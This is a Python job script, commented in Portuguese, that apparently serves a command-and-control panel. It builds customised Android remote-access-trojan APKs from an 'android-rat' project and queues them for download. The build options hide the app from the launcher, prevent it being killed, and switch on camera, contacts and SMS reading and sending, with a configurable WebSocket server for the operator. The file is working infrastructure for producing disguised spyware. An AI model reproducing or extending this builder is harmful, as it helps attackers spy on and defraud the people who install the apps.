"""
Job builder de APKs — roda SOB DEMANDA no Northflank (job manual gangstar-apk-builder).

Por quê existe: no free tier o serviço cc é preso em 0.2 vCPU/512MB E tem liveness
probe — o gradle saturava a CPU, a sonda de saúde falhava e o kubelet reciclava o
container no meio do build (corrida ~50/50). O job não tem liveness nem rollout:
roda até terminar. O volume compartilhado é o barramento entre os dois:

  volume/queue/<build_id>.json    pedido do build (params) — escrito pelo C&C
  volume/queue/icon_<id>.png      ícone do pedido
  volume/results/<build_id>.json  progresso/resultado ao vivo — lido pelo C&C
  volume/downloads/<apk>.apk      APK final — servido pelo C&C

O job termina sozinho quando a fila esvazia + IDLE_EXIT_SEC de silêncio
(Northflank cobra job por segundo rodado, não por mês).
"""

import json
import os
import re
import shutil
import tempfile
import threading
import time
from pathlib import Path

VOL = Path(os.environ.get("GANGSTAR_VOLUME_DIR", "/app/volume"))
QUEUE = VOL / "queue"
RESULTS = VOL / "results"
DOWNLOADS = VOL / "downloads"
IDLE_EXIT_SEC = float(os.environ.get("GANGSTAR_JOB_IDLE_EXIT_SEC", "90"))


def _result_path(build_id: str) -> Path:
    return RESULTS / f"{build_id}.json"


def write_result(build_id: str, **kw) -> None:
    """Escreve o resultado de forma atômica (tmp -> rename) para o C&C ler sem rasgar."""
    RESULTS.mkdir(parents=True, exist_ok=True)
    path = _result_path(build_id)
    data = {}
    if path.exists():
        try:
            data = json.loads(path.read_text(encoding="utf-8"))
        except Exception:
            data = {}
    data.update(kw)
    tmp = path.with_name(path.stem + ".tmp")
    tmp.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
    os.replace(tmp, path)


def _start_ticker(build_id: str, stop: threading.Event, emit=None) -> None:
    """Mesma ideia do ticker do main.py: barra 30->88% suave enquanto o gradle roda."""
    emit = emit or write_result
    messages = [
        (35, "Processando manifestos e empacotando assets..."),
        (45, "Compilando recursos Android e bytecode DEX..."),
        (55, "Executando tarefas de compilação Gradle..."),
        (65, "Processando bibliotecas e classes Java/Kotlin..."),
        (75, "Otimizando APK e alinhando estrutura zip..."),
        (82, "Assinando APK com chave de segurança..."),
        (88, "Finalizando empacotamento e verificando assinaturas..."),
    ]

    def run():
        idx = 0
        pct = 30
        while not stop.is_set():
            time.sleep(1.2)
            if stop.is_set():
                break
            pct += 2
            if idx < len(messages) and pct >= messages[idx][0]:
                emit(build_id, message=messages[idx][1])
                idx = min(idx + 1, len(messages) - 1)
            emit(build_id, progress=min(pct, 88))

    t = threading.Thread(target=run, daemon=True)
    t.start()


def _android_rat_root() -> str:
    """android-rat como irmão do server (repo) ou /app/android-rat (imagem)."""
    here = os.path.dirname(os.path.abspath(__file__))
    for cand in (os.path.join(here, "..", "android-rat"), os.path.join(here, "android-rat")):
        if os.path.isdir(cand):
            return cand
    return os.path.join(here, "android-rat")


def run_build(build_id: str, params: dict, publish=None) -> None:
    """Compila o APK e publica o resultado. `publish` default = arquivo no volume;
    o modo servidor (apk_job_server) passa um callback em memória."""
    emit = publish or write_result
    from apk_builder import APKBuilder

    emit(build_id, status="building", progress=10, message="Iniciando build no job...")

    temp_dir = tempfile.mkdtemp()
    icon_src = QUEUE / f"icon_{build_id}.png"
    icon_path = None
    if icon_src.exists():
        icon_path = os.path.join(temp_dir, "icon.png")
        shutil.copyfile(icon_src, icon_path)

    emit(build_id, progress=20, message="Preparando projeto...")

    safe_name = re.sub(r"[^a-zA-Z0-9_-]", "_", (params.get("app_name") or "app").strip()) or "app"
    builder = APKBuilder(_android_rat_root(), params.get("server_ws_url") or "wss://localhost/ws")
    output_apk = os.path.join(temp_dir, f"{safe_name}.apk")

    stop = threading.Event()
    _start_ticker(build_id, stop, emit)
    try:
        success = builder.build_custom_apk(
            app_name=params.get("app_name") or "app",
            icon_path=icon_path,
            output_path=output_apk,
            webview_url=params.get("webview_url"),
            hide_from_launcher=bool(params.get("hide_from_launcher")),
            enable_anti_kill=bool(params.get("enable_anti_kill", True)),
            language=params.get("language") or "pt",
            enable_camera=bool(params.get("enable_camera", True)),
            enable_contacts=bool(params.get("enable_contacts", True)),
            enable_send_sms=bool(params.get("enable_send_sms", True)),
            enable_read_sms=bool(params.get("enable_read_sms", True)),
        )
    finally:
        stop.set()

    if not success:
        emit(build_id, status="error", progress=0,
             message=getattr(builder, "last_error", "") or "Erro na compilação")
        return

    DOWNLOADS.mkdir(parents=True, exist_ok=True)
    apk_filename = f"{safe_name}_{build_id}.apk"
    final_apk = DOWNLOADS / apk_filename
    shutil.copyfile(output_apk, final_apk)
    shutil.rmtree(temp_dir, ignore_errors=True)

    emit(build_id, status="done", progress=100, message="Concluído!",
         apk_name=apk_filename,
         download_url=f"/api/download-apk/{apk_filename}")


def main() -> None:
    QUEUE.mkdir(parents=True, exist_ok=True)
    RESULTS.mkdir(parents=True, exist_ok=True)
    DOWNLOADS.mkdir(parents=True, exist_ok=True)
    print(f"[APK-JOB] up — fila={QUEUE} resultados={RESULTS} downloads={DOWNLOADS}", flush=True)

    last_active = time.time()
    while True:
        pending = sorted(q for q in QUEUE.glob("*.json") if not _result_path(q.stem).exists())
        if pending:
            for q in pending:
                build_id = q.stem
                try:
                    params = json.loads(q.read_text(encoding="utf-8"))
                except Exception as e:
                    write_result(build_id, status="error", progress=0,
                                 message=f"Pedido corrompido: {e}")
                    continue
                params.setdefault("build_id", build_id)
                print(f"[APK-JOB] build {build_id}: {params.get('app_name')}", flush=True)
                try:
                    run_build(build_id, params)
                except Exception as e:
                    write_result(build_id, status="error", progress=0, message=str(e))
                print(f"[APK-JOB] build {build_id} finalizado", flush=True)
            last_active = time.time()
        else:
            if time.time() - last_active > IDLE_EXIT_SEC:
                print("[APK-JOB] fila vazia + silêncio — job encerrando", flush=True)
                return
            time.sleep(5)


if __name__ == "__main__":
    main()